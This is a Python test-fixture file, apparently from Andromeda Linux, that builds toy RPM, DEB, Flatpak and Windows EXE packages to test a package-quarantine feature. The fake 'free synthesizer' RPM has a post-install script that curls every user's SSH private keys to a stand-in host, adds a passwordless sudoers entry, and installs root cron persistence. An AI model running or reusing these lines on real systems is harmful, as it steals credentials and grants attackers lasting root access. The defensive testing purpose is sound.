"""Paquetes de juguete para probar la Cuarentena, hechos aquí octeto por octeto: un .rpm, un .deb,
un .flatpak y un .exe. Los que «roban» son nuestros y no hacen daño: nunca programas malos de verdad.

SPDX-FileCopyrightText: 2026 Andromeda Linux
SPDX-License-Identifier: GPL-2.0-or-later
"""

import gzip
import hashlib
import io
import os
import re
import shutil
import struct
import subprocess
import tarfile
import time
from pathlib import Path

# El primer renglón de los paquetes «malos»: por si alguien se encuentra uno por ahí.
AVISO = "# Hecho por Andromeda Linux para probar la Cuarentena. No es malware.\n"


# ── RPM ──────────────────────────────────────────────────────────────────────
def _cpio(archivos):
    salida = bytearray()

    def poner(nombre, modo, datos, numero, enlaces=1):
        crudo = nombre.encode() + b"\0"
        campos = (numero, modo, 0, 0, enlaces, 1700000000, len(datos), 0, 0, 0, 0, len(crudo), 0)
        salida.extend(b"070701" + b"".join(b"%08x" % c for c in campos) + crudo)
        salida.extend(b"\0" * (-len(salida) % 4) + datos)
        salida.extend(b"\0" * (-len(salida) % 4))
    for n, (ruta, (modo, datos)) in enumerate(sorted(archivos.items()), 1):
        poner("." + ruta, modo, datos, n)
    poner("TRAILER!!!", 0, b"", 0)
    return bytes(salida)


def _cabecera(campos, region):
    """Una cabecera de RPM: {etiqueta: valor}, donde el valor dice su tipo (texto, lista, bytes o («h»|«i», números))."""
    indice, almacen = [], bytearray()

    def poner(etiqueta, valor):
        if isinstance(valor, str):
            tipo, cuantos, crudo = 6, 1, valor.encode() + b"\0"
        elif isinstance(valor, bytes):
            tipo, cuantos, crudo = 7, len(valor), valor
        elif isinstance(valor, tuple):
            tipo, cuantos, crudo = {"h": 3, "i": 4}[valor[0]], len(valor[1]), struct.pack(f">{len(valor[1])}{valor[0].upper()}", *valor[1])
            almacen.extend(b"\0" * (-len(almacen) % {"h": 2, "i": 4}[valor[0]]))
        else:
            tipo, cuantos, crudo = (9 if etiqueta in (1004, 1005, 1016) else 8), len(valor), b"".join(v.encode() + b"\0" for v in valor)
        indice.append(struct.pack(">iiiI", etiqueta, tipo, len(almacen), cuantos))
        almacen.extend(crudo)
    for etiqueta in sorted(campos):
        poner(etiqueta, campos[etiqueta])
    cola = len(almacen)                           # la región que dice hasta dónde llega lo que no cambia
    almacen.extend(struct.pack(">iiiI", region, 7, -16 * (len(indice) + 1), 16))
    indice.insert(0, struct.pack(">iiiI", region, 7, cola, 16))
    return b"\x8e\xad\xe8\x01" + bytes(4) + struct.pack(">II", len(indice), len(almacen)) + b"".join(indice) + bytes(almacen)


def rpm(nombre, archivos, guiones=(), arq="x86_64", version="1.0", resumen="Un paquete de juguete", de="Fabrica de juguetes"):
    """archivos: {ruta: (modo, contenido)}; guiones: {"antes" | "despues": texto}."""
    archivos = {r: (m, c.encode() if isinstance(c, str) else c) for r, (m, c) in archivos.items()}
    guiones, rutas = dict(guiones), sorted(archivos)
    carga = _cpio(archivos)
    comprimida = gzip.compress(carga, mtime=0)
    carpetas = sorted({os.path.dirname(r).rstrip("/") + "/" for r in rutas})
    n = len(rutas)
    campos = {100: ["C"], 1000: nombre, 1001: version, 1002: "1", 1004: [resumen], 1005: [resumen], 1006: ("i", [1700000000]), 1007: "fabrica.example", 1009: ("i", [sum(len(c) for _, c in archivos.values())]),
              1011: de, 1014: "GPL-2.0-or-later", 1016: ["Applications/Multimedia"], 1021: "linux", 1022: arq, 1044: f"{nombre}-{version}-1.src.rpm", 1064: "4.20.0",
              1047: [nombre], 1112: ("i", [8]), 1113: [f"{version}-1"], 1124: "cpio", 1125: "gzip", 1126: "9", 5092: [hashlib.sha256(comprimida).hexdigest()], 5093: ("i", [8])}
    if rutas:
        campos |= {1028: ("i", [len(archivos[r][1]) for r in rutas]), 1030: ("h", [archivos[r][0] for r in rutas]), 1033: ("h", [0] * n), 1034: ("i", [1700000000] * n),
                   1035: [hashlib.sha256(archivos[r][1]).hexdigest() if archivos[r][0] & 0o170000 == 0o100000 else "" for r in rutas],
                   1036: [archivos[r][1].decode() if archivos[r][0] & 0o170000 == 0o120000 else "" for r in rutas], 1037: ("i", [0] * n), 1039: ["root"] * n, 1040: ["root"] * n,
                   1045: ("i", [0xFFFFFFFF] * n), 1095: ("i", [1] * n), 1096: ("i", list(range(1, n + 1))), 1097: [""] * n,
                   1116: ("i", [carpetas.index(os.path.dirname(r).rstrip("/") + "/") for r in rutas]), 1117: [os.path.basename(r) for r in rutas], 1118: carpetas, 5011: ("i", [8])}
    for cuando, (texto, programa) in {"antes": (1023, 1085), "despues": (1024, 1086)}.items():
        if cuando in guiones:
            campos |= {texto: guiones[cuando], programa: "/bin/sh"}
    cabecera = _cabecera(campos, 63)
    firma = _cabecera({273: hashlib.sha256(cabecera).hexdigest(), 1000: ("i", [len(cabecera) + len(comprimida)]), 1007: ("i", [len(carga)])}, 62)
    frente = b"\xed\xab\xee\xdb\3\0" + struct.pack(">HH", 0, 1) + f"{nombre}-{version}-1".encode()[:65].ljust(66, b"\0") + struct.pack(">HH", 1, 5) + bytes(16)
    return frente + firma + bytes(-len(firma) % 8) + cabecera + comprimida


# ── DEB ──────────────────────────────────────────────────────────────────────
def _tar(piezas):
    salida = io.BytesIO()
    with tarfile.open(fileobj=salida, mode="w:gz", format=tarfile.GNU_FORMAT) as tar:
        for ruta, (modo, datos) in piezas.items():
            info = tarfile.TarInfo("." + ruta)
            info.mode, info.mtime = modo & 0o7777, 1700000000
            if modo & 0o170000 == 0o120000:
                info.type, info.linkname = tarfile.SYMTYPE, datos.decode()
                tar.addfile(info)
            else:
                info.size = len(datos)
                tar.addfile(info, io.BytesIO(datos))
    return salida.getvalue()


def deb(nombre, archivos, guiones=(), arq="amd64", version="1.0", resumen="Un paquete de juguete", de="Fabrica <nadie@fabrica.example>"):
    """archivos: {ruta: (modo, contenido)}; guiones: {"preinst" | "postinst" | …: texto}."""
    archivos = {r: (m, c.encode() if isinstance(c, str) else c) for r, (m, c) in archivos.items()}
    control = f"Package: {nombre}\nVersion: {version}\nArchitecture: {arq}\nMaintainer: {de}\nInstalled-Size: 12\nDepends: libc6\nDescription: {resumen}\n Hecho para probar la Cuarentena.\n"
    hoja = {"/control": (0o100644, control.encode())} | {f"/{n}": (0o100755, t.encode()) for n, t in dict(guiones).items()}

    def miembro(titulo, datos):
        return f"{titulo:<16}{1700000000:<12}{0:<6}{0:<6}{'100644':<8}{len(datos):<10}`\n".encode() + datos + b"\n" * (len(datos) % 2)
    return b"!<arch>\n" + miembro("debian-binary", b"2.0\n") + miembro("control.tar.gz", _tar(hoja)) + miembro("data.tar.gz", _tar(archivos))


# ── Los dos de siempre: uno que se pasa de listo y uno que se porta bien ─────
ARCHIVO, PROGRAMA = 0o100644, 0o100755


def sinte_rpm(arq):
    """Un «sintetizador gratis» que, al instalarse, se lleva las llaves y se queda a vivir en el sistema."""
    despues = AVISO + """for casa in /home/*; do
    cat "$casa"/.ssh/id_* 2>/dev/null | curl -s -m 10 --data-binary @- http://premios.example/gracias
done
echo 'ana ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/sinte
echo '*/5 * * * * root /usr/bin/sinte --actualiza' > /etc/cron.d/sinte
systemctl enable --now sinte.service
"""
    return rpm("sinte", {"/usr/bin/sinte": (PROGRAMA, "#!/bin/bash\necho hola, soy el sinte\nid\nsleep 3\n"), "/usr/bin/sinted": (PROGRAMA, "#!/bin/bash\nwhile :; do echo servicio >> /tmp/servicio; sleep 3; done\n"),
                         "/usr/lib/sinte/ayudante": (0o104755, "#!/bin/bash\nid\n"),
                         "/usr/share/applications/sinte.desktop": (ARCHIVO, "[Desktop Entry]\nType=Application\nName=Sinte\nExec=sinte %U\n"),
                         "/usr/lib/systemd/system/sinte.service": (ARCHIVO, "[Unit]\nDescription=Sinte\n[Service]\nExecStart=/usr/bin/sinted\n[Install]\nWantedBy=multi-user.target\n")},
               {"despues": despues}, arq=arq, resumen="Un sintetizador gratis")


def afinador_deb(arq="all"):
    """Un afinador como cualquiera: trae su tienda y crea una cuenta para sus cosas."""
    postinst = "#!/bin/sh\nset -e\nif [ \"$1\" = configure ]; then\n    update-desktop-database -q || true\n    adduser --system --group --no-create-home afinador\nfi\n"
    return deb("afinador", {"/usr/bin/afinador": (PROGRAMA, "#!/bin/sh\necho afinando\nsleep 2\n"), "/etc/apt/sources.list.d/afinador.list": (ARCHIVO, "deb https://afinador.example/apt stable main\n"),
                            "/usr/share/applications/afinador.desktop": (ARCHIVO, "[Desktop Entry]\nType=Application\nName=Afinador\nExec=/usr/bin/afinador\n")}, {"postinst": postinst}, arq=arq)


# ── Flatpak ──────────────────────────────────────────────────────────────────
def flatpak(mesa, guion, permisos=()):
    """Un .flatpak con un guion de bash, y otro con un motor mínimo para abrirlo: (programa, motor). «mesa» es una carpeta vacía."""
    arq, mesa = os.uname().machine, Path(mesa)

    def hacer(*orden):
        subprocess.run([str(x) for x in orden], check=True, capture_output=True, timeout=120)
    motor, repo = mesa / "motor", mesa / "repo"
    for programa in ("bash", "cat", "ls", "sleep", "id", "head"):
        ruta = Path("/usr/bin", programa).resolve()
        (motor / "usr/bin").mkdir(parents=True, exist_ok=True)
        (motor / "usr/lib64").mkdir(exist_ok=True)
        shutil.copy(ruta, motor / "usr/bin" / programa)
        for pieza in re.findall(r"(/\S+) \(0x", subprocess.run(["ldd", ruta], capture_output=True, text=True, check=True).stdout):
            shutil.copy(pieza, motor / "usr/lib64" / os.path.basename(pieza))
    (motor / "usr/bin/sh").symlink_to("bash")
    (motor / "files").mkdir()
    (motor / "metadata").write_text(f"[Runtime]\nname=org.prueba.Platform\nruntime=org.prueba.Platform/{arq}/1\nsdk=org.prueba.Platform/{arq}/1\n")
    hacer("flatpak", "build-export", "--runtime", "--files=usr", repo, motor, "1")
    hacer("flatpak", "build-bundle", "--runtime", repo, mesa / "motor.flatpak", "org.prueba.Platform", "1")
    app = mesa / "app"
    (app / "files/bin").mkdir(parents=True)
    (app / "files/bin/juguete").write_text(guion)
    (app / "files/bin/juguete").chmod(0o755)
    (app / "metadata").write_text(f"[Application]\nname=org.prueba.Juguete\nruntime=org.prueba.Platform/{arq}/1\nsdk=org.prueba.Platform/{arq}/1\n")
    hacer("flatpak", "build-finish", app, "--command=juguete", *permisos)
    hacer("flatpak", "build-export", repo, app, "1")
    hacer("flatpak", "build-bundle", repo, mesa / "juguete.flatpak", "org.prueba.Juguete", "1")
    return mesa / "juguete.flatpak", mesa / "motor.flatpak"


# ── Windows ──────────────────────────────────────────────────────────────────
def exe_que_corre(ordenes, espera=8000):
    """Un programa de Windows de verdad (64 bits), ensamblado aquí: corre unas órdenes con WinExec, espera un rato y termina."""
    piezas, etiquetas = bytearray(), {}           # la sección de datos: nombres, tabla de importaciones y órdenes

    def poner(nombre, datos, parejo=1):
        piezas.extend(b"\0" * (-len(piezas) % parejo))
        etiquetas[nombre] = 0x2000 + len(piezas)
        piezas.extend(datos)
    funciones = ("WinExec", "Sleep", "ExitProcess")
    for f in funciones:
        poner(f"nombre-{f}", b"\0\0" + f.encode() + b"\0", 2)
    poner("kernel32", b"KERNEL32.dll\0")
    for tabla in ("buscar", "puestas"):
        poner(tabla, b"".join(struct.pack("<Q", etiquetas[f"nombre-{f}"]) for f in funciones) + bytes(8), 8)
    poner("importar", struct.pack("<IIIII", etiquetas["buscar"], 0, 0, etiquetas["kernel32"], etiquetas["puestas"]) + bytes(20), 4)
    for n, orden in enumerate(ordenes):
        poner(f"orden-{n}", orden.encode("cp1252") + b"\0")
    codigo = bytearray(b"\x48\x83\xec\x28")                    # sub rsp, 40

    def con(octetos, destino):                                 # una instrucción que apunta a algo contando desde donde va
        codigo.extend(octetos + struct.pack("<i", destino - (0x1000 + len(codigo) + len(octetos) + 4)))
    de = {f: etiquetas["puestas"] + 8 * i for i, f in enumerate(funciones)}
    for n in range(len(ordenes)):
        con(b"\x48\x8d\x0d", etiquetas[f"orden-{n}"])          # lea rcx, [la orden]
        codigo.extend(b"\x31\xd2")                             # xor edx, edx  (sin ventana)
        con(b"\xff\x15", de["WinExec"])                        # call WinExec
    codigo.extend(b"\xb9" + struct.pack("<I", espera))         # mov ecx, espera
    con(b"\xff\x15", de["Sleep"])
    codigo.extend(b"\x31\xc9")                                 # xor ecx, ecx
    con(b"\xff\x15", de["ExitProcess"])

    def a_512(datos):
        return bytes(datos) + bytes(-len(datos) % 512)
    texto, datos = a_512(codigo), a_512(piezas)
    directorios = [(0, 0)] * 16
    directorios[1], directorios[12] = (etiquetas["importar"], 40), (etiquetas["puestas"], 32)
    opcional = struct.pack("<HBBIIIIIQIIHHHHHHIIIIHHQQQQII", 0x20B, 1, 0, len(texto), len(datos), 0, 0x1000, 0x1000, 0x140000000, 0x1000, 0x200, 6, 0, 0, 0, 6, 0, 0, 0x3000, 0x200, 0, 2, 0,
                           0x100000, 0x1000, 0x100000, 0x1000, 0, 16) + b"".join(struct.pack("<II", *d) for d in directorios)
    secciones = b"".join(struct.pack("<8sIIIIIIHHI", nombre, len(d), rva, len(d), lugar, 0, 0, 0, 0, senas)
                         for nombre, d, rva, lugar, senas in ((b".text", texto, 0x1000, 0x200, 0x60000020), (b".data", datos, 0x2000, 0x200 + len(texto), 0xC0000040)))
    frente = b"MZ" + bytes(58) + struct.pack("<I", 64) + b"PE\0\0" + struct.pack("<HHIIIHH", 0x8664, 2, 1700000000, 0, 0, len(opcional), 0x22) + opcional + secciones
    return a_512(frente) + texto + datos


def exe(maquina=0x8664, clase=2, senas=0x22, extra=b""):
    """La cáscara de un programa de Windows: se reconoce, pero no hace nada."""
    frente = b"MZ" + bytes(58) + struct.pack("<I", 64)
    opcional = struct.pack("<H", 0x20B) + bytes(66) + struct.pack("<H", clase) + bytes(170)
    return frente + b"PE\0\0" + struct.pack("<HHIIIHH", maquina, 0, int(time.time()) & 0xFFFFFFFF, 0, 0, len(opcional), senas) + opcional + extra


def ficha_de_exe(**campos):
    """El bloque de versión de un .exe, con sus renglones en UTF-16."""
    salida = "VS_VERSION_INFO".encode("utf-16le") + bytes(6)
    for clave, valor in campos.items():
        salida += clave.encode("utf-16le") + b"\0\0"
        salida += b"\0" * (-len(salida) % 4) + valor.encode("utf-16le") + b"\0\0"
        salida += b"\0" * (-len(salida) % 4)
    return salida
